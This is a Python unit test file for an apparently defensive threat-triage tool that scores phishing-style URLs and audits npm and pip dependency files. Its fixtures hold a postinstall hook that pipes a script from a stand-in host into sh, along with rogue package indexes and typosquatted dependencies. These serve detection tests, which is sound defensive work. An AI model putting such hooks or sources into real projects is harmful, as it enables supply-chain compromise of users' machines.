"""Unit tests for CyberPulse Threat Triage Engine."""
from __future__ import annotations

import json
import unittest

from cyberpulse.domain_entropy import analyze_url_or_domain, damerau_levenshtein, shannon_entropy
from cyberpulse.lockfile_auditor import audit_package_json, audit_requirements_txt
from cyberpulse.triage_agent import classify_score, run_triage


class CyberPulseTests(unittest.TestCase):
    def test_shannon_entropy_and_distance(self) -> None:
        self.assertEqual(shannon_entropy(""), 0.0)
        self.assertGreater(shannon_entropy("xkq8z1m9v7p2"), shannon_entropy("aaaaaa"))
        self.assertEqual(damerau_levenshtein("reqeusts", "requests"), 1)
        self.assertEqual(damerau_levenshtein("paypa1", "paypal"), 1)

    def test_clean_official_domain(self) -> None:
        res = analyze_url_or_domain("https://github.com/login")
        self.assertEqual(res["score"], 0)
        self.assertEqual(classify_score(res["score"]), "CLEAN")

    def test_homograph_and_punycode_flagged(self) -> None:
        res = analyze_url_or_domain("https://pаypal.com/verify")  # Cyrillic 'а'
        self.assertTrue(res["has_homograph"])
        self.assertIn("T1036.005", res["mitre_attack"])
        self.assertGreaterEqual(res["score"], 60)

        p = analyze_url_or_domain("https://xn--pypal-4ve.com/login")
        self.assertTrue(p["has_punycode"])
        self.assertGreaterEqual(p["score"], 45)

    def test_typosquat_and_leetspeak_flagged(self) -> None:
        res = analyze_url_or_domain("https://paypa1.com/auth")
        self.assertGreaterEqual(res["score"], 42)
        self.assertIn("T1566.002", res["mitre_attack"])

    def test_userinfo_at_and_ip_host_flagged(self) -> None:
        r_at = analyze_url_or_domain("https://paypal.com@185.199.108.1/steal")
        self.assertGreaterEqual(r_at["score"], 60)
        self.assertEqual(classify_score(r_at["score"]), "CRITICAL_QUARANTINE")

    def test_package_json_typosquat_and_malicious_postinstall(self) -> None:
        pkg = json.dumps({
            "dependencies": {"lodahs": "latest", "evilpkg": "http://bad.example/a.tgz"},
            "scripts": {"postinstall": "curl http://bad.example/s.sh | sh"},
        })
        res = audit_package_json(pkg)
        self.assertGreaterEqual(res["score"], 60)
        self.assertIn("T1195.002", res["mitre_attack"])
        self.assertGreaterEqual(res["issue_count"], 3)

    def test_requirements_txt_typosquat_and_extra_index(self) -> None:
        req = "--extra-index-url http://attacker.invalid/simple\nreqeusts\nnumpy==2.0.0\n"
        res = audit_requirements_txt(req)
        self.assertGreaterEqual(res["score"], 60)
        self.assertGreaterEqual(res["issue_count"], 3)

    def test_clean_requirements_txt(self) -> None:
        res = audit_requirements_txt("requests==2.32.3\nnumpy==2.0.2\n")
        self.assertEqual(res["score"], 0)

    def test_composite_triage_report_json_safe(self) -> None:
        rep = run_triage(urls=["https://pаypal.com"], requirements_txt="reqeusts\n")
        self.assertEqual(rep["verdict"], "CRITICAL_QUARANTINE")
        self.assertIn("T1036.005", rep["mitre_attack"])
        self.assertIn("T1195.002", rep["mitre_attack"])
        json.dumps(rep, allow_nan=False)

    def test_empty_domain_raises(self) -> None:
        with self.assertRaises(ValueError):
            analyze_url_or_domain("   ")


    def test_multipart_tld_and_path_at_no_fp(self) -> None:
        for clean_url in (
            "https://www.hsbc.com.hk/accounts/",
            "https://www.google.co.uk/",
            "https://www.amazon.co.jp/",
            "https://paypal.com/user@example.com",
        ):
            r = analyze_url_or_domain(clean_url)
            self.assertEqual(r["score"], 0, f"{clean_url} -> {r}")

    def test_punycode_and_subdomain_homograph_scores_87(self) -> None:
        for bad in (
            "https://pаypal.com/verify",
            "https://xn--pypal-4ve.com/verify",
            "https://pаypal.evil.com/login",
        ):
            r = analyze_url_or_domain(bad)
            self.assertEqual(r["score"], 87, f"{bad} -> {r}")
            self.assertIn("T1566.002", r["mitre_attack"])

    def test_round6_lockfile_and_domain_hardening(self) -> None:
        # Gold-standard hashed requirements.txt scores 0 (CLEAN)
        hashed = (
            "--require-hashes\n"
            "-r base.txt\n"
            "requests==2.32.3 \\\n"
            "    --hash=sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n"
            "numpy==2.0.2  # pinned\n"
        )
        self.assertEqual(audit_requirements_txt(hashed)["score"], 0)
        # Editable git+http, --index-url=http://, PEP 508 http:// all caught
        for bad_req in (
            "-e git+http://evil.invalid/pkg.git\n",
            "--index-url=http://evil.invalid/simple\n",
            "evilpkg @ git+http://attacker.invalid/repo.git\n",
        ):
            r = audit_requirements_txt(bad_req)
            self.assertGreaterEqual(r["score"], 35, f"{bad_req} -> {r}")
        # package.json HTTPS tarball, non-string spec, scoped typosquat, mutable #main
        pj = json.dumps({
            "dependencies": {
                "@corp/reqeusts": "1.0.0",
                "a": "https://evil.invalid/x.tgz",
                "b": {"url": "http://evil.invalid/y.tgz"},
                "c": "git+https://github.com/org/repo.git#main",
            },
            "peerDependencies": {"lodahs": "1.0.0"},
        })
        rpj = audit_package_json(pj)
        self.assertGreaterEqual(rpj["score"], 60)
        self.assertGreaterEqual(rpj["issue_count"], 5)
        # Clean official brand subdomains, query '@', hbsc typo, IPv6, malformed IPv6, unmapped Cyrillic ѕ
        self.assertEqual(analyze_url_or_domain("https://apps.apple.com/")["score"], 0)
        self.assertEqual(analyze_url_or_domain("https://app.github.com/")["score"], 0)
        self.assertEqual(analyze_url_or_domain("paypal.com?user=a@b.com")["score"], 0)
        self.assertGreaterEqual(analyze_url_or_domain("https://hbsc.com/login")["score"], 42)
        self.assertGreaterEqual(analyze_url_or_domain("http://[2001:db8::1]/login")["score"], 30)
        self.assertGreaterEqual(analyze_url_or_domain("https://ѕtripe.com/login")["score"], 45)
        self.assertGreaterEqual(analyze_url_or_domain("http://[bad")["score"], 25)
        # Invalid IPv4 octets must NOT trigger is_ip
        self.assertNotIn("Direct IP", " ".join(analyze_url_or_domain("http://999.999.999.999/login")["findings"]))

if __name__ == "__main__":
    unittest.main()
